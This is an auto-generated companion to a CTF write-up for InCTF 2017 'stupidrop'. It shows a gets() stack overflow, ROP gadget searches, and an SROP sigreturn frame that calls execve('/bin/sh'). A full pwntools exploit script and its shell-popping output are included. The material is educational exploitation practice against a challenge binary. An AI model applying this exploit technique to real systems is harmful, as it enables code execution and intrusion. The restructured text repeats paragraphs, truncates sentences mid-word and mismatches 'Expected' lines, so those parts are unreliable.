# Inctf 2017 stupidrop

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F2897E2585D80A43`
> Repository: guyinatuxedo/nightmare
> Original path: modules/16-srop/inctf17_stupidrop/readme.md
> Source: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/16-srop/inctf17_stupidrop/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `decompilation`
**Platform:** Unknown
**Difficulty:** 

## Description

Looking at the main function, we can see an obvious bug: So it uses gets, which gives us a buffer overflow (when we check the offset, we see it is 0x38) that we can hit the saved return address with. Since there is no Stack Canary, we will be able to get code execution without a leak.

## Concept

Looking at the main function, we can see an obvious bug: So it uses gets, which gives us a buffer overflow (when we check the offset, we see it is 0x38) that we can hit the saved return address with. Since there is no Stack Canary, we will be able to get code execution without a leak.

## Objective

Reproduce the documented solution for Inctf 2017 stupidrop and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reversing
- Writing /bin/sh
- Writing /bin/sh (command 2)
- SROP attack

## Tools

python, pwntools, gdb, checksec, file, ghidra

## Phases

### analysis: Reversing

Looking at the main function, we can see an obvious bug: So it uses gets, which gives us a buffer overflow (when we check the offset, we see it is 0x38) that we can hit the saved return address with. Since there is no Stack Canary, we will be able to get code execution without a leak.

Documented artifact:
undefined8 main(void)

{
  char input [48];
 
  setvbuf(stdout,(char *)0x0,2,0);
  alarm(0x20);
  gets(input);
  return 0;
}

**Expected:** gives us a buffer overflow (when we check the offset, we see it is 0x38) that we can hit the saved return address with.

### analysis: Writing /bin/sh

So for our exploit, we will be using an SROP attack to jump to a syscall, and make an execve("/bin/sh", NULL, NULL) call. To do that, we will need to write /bin/sh\x00 somewhere to memory, at an address we know. Looking at the bss in Ghidra, we see that 0x601050 would probably be a good candidate. This is because it doesn't look like anything is stored there that would mess with what we are doing, we know it's address (thanks to no PIE), and that it is in a memory region that we can read and wri

Documented artifact:
00601050 00              undefined1 00h
        00601051 00              ??         00h
        00601052 00              ??         00h
        00601053 00              ??         00h
        00601054 00              ??         00h
        00601055 00              ??         00h
        00601056 00              ??         00h
        00601057 00              ??         00h

**Expected:** we see that 0x601050 would probably be a good candidate.

### analysis: Writing /bin/sh (command 2)

So for our exploit, we will be using an SROP attack to jump to a syscall, and make an execve("/bin/sh", NULL, NULL) call. To do that, we will need to write /bin/sh\x00 somewhere to memory, at an address we know. Looking at the bss in Ghidra, we see that 0x601050 would probably be a good candidate. This is because it doesn't look like anything is stored there that would mess with what we are doing, we know it's address (thanks to no PIE), and that it is in a memory region that we can read and wri

```bash
python ROPgadget.py --binary stupidrop | grep "pop rdi"
0x00000000004006a3 : pop rdi ; ret
```

**Expected:** we see that 0x601050 would probably be a good candidate.

### exploitation: SROP attack

Now that we have rax set to 0xf, space on the stack to store our sigreturn frame, and we have a syscall rop gadget: So we have everything we need to make the sigreturn. So we have control over all of the registers. Since we have the syscall rop gadget and a pointer to /bin/sh, we can make the execve("/bin/sh", NULL, NULL) call. In order to get that, we will have the following registers set accordingly: That syscall will pop a shell for us. We will just store the frame right after the srop syscal

```bash
python ROPgadget.py --binary stupidrop | grep syscall
0x000000000040063e : syscall
```

**Expected:** return frame, and we have a syscall rop gadget: So we have everything we need to make the sigreturn.

### exploitation: SROP attack (command 2)

Now that we have rax set to 0xf, space on the stack to store our sigreturn frame, and we have a syscall rop gadget: So we have everything we need to make the sigreturn. So we have control over all of the registers. Since we have the syscall rop gadget and a pointer to /bin/sh, we can make the execve("/bin/sh", NULL, NULL) call. In order to get that, we will have the following registers set accordingly: That syscall will pop a shell for us. We will just store the frame right after the srop syscal

Documented artifact:
rip:  0x40063e (address of syscall rop gadget)
rax:  0x3b (specify execve syscall)
rdi:  0x601050 (pointer to "/bin/sh")
rsi:  0x0 (specify no arguments)
rdx:  0x0 (specify no enviornment variables)

**Expected:** return frame, and we have a syscall rop gadget: So we have everything we need to make the sigreturn.

### exploitation: Exploit

Putting it all together, we get the following exploit: When we run it: Just like that, we popped a shell!

```text
from pwn import *

# Establish the target
target = process('./stupidrop')
gdb.attach(target, gdbscript='b *0x400289')

elf = ELF('stupidrop')

context.arch = "amd64"

# Establish needed gadgets
syscall = p64(0x40063e)
popRdi = p64(0x4006a3)

# Establish needed functions
gets = p64(elf.symbols['gets'])
alarm = p64(elf.symbols['alarm'])

# Establish address where we will write "/bin/sh"
binshAdr = p64(0x601050)

# Filler to return address
payload = ""
payload += "0"*0x38

# Use gets to write "/bin/sh" to 0x601050
payload += popRdi
payload += binshAdr
payload += gets

# Use alarm to set the rax register to 0xf
payload += popRdi
payload += p64(0xf)
payload += alarm
payload += popRdi
payload += p64(0x0)
payload += alarm

# Execute the SROP to make the execve call
frame = SigreturnFrame()

# Specify rip to point to the syscall instruction
frame.rip = 0x40063e

# Prep the registers for the execve syscall
frame.rax = 0x3b
frame.rdi = 0x601050
frame.rsi = 0x0
frame.rdx = 0x0

# Add the sigreturn frame to the payload, and make the syscall
payload += syscall
payload += str(frame)

# Send the payload
target.sendline(payload)

# Send "/bin/sh" to the gets call
raw_input()
target.sendline("/bin/sh\x00")

target.interactive()
```

### exploitation: Exploit (command 2)

Putting it all together, we get the following exploit: When we run it: Just like that, we popped a shell!

```bash
python exploit.py
[+] Starting local process './stupidrop': pid 10520
[*] running in new terminal: /usr/bin/gdb -q  "./stupidrop" 10520 -x "/tmp/pwnyQjXEX.gdb"
[+] Waiting for debugger: Done
[*] '/Hackery/pod/modules/srop/inctf17_stupidrop/stupidrop'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)

[*] Switching to interactive mode
w
 22:09:26 up  3:22,  1 user,  load average: 1.56, 1.80, 1.86
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
guyinatu :0       :0               18:47   ?xdm?  15:46   0.00s /usr/lib/gdm3/gdm-x-session --run-script env GNOME_SHELL_SESSION_MODE=ubuntu /usr/bin/gnome-session --session=ubuntu
ls
ROPgadget.py  core  exploit.py    readme.md  stupidrop
```

## Source

- Repository: `guyinatuxedo/nightmare`
- Path: `modules/16-srop/inctf17_stupidrop/readme.md`
- Commit: `c1d643aeade6893944fea413694dbd46f56fa197`
- URL: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/16-srop/inctf17_stupidrop/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
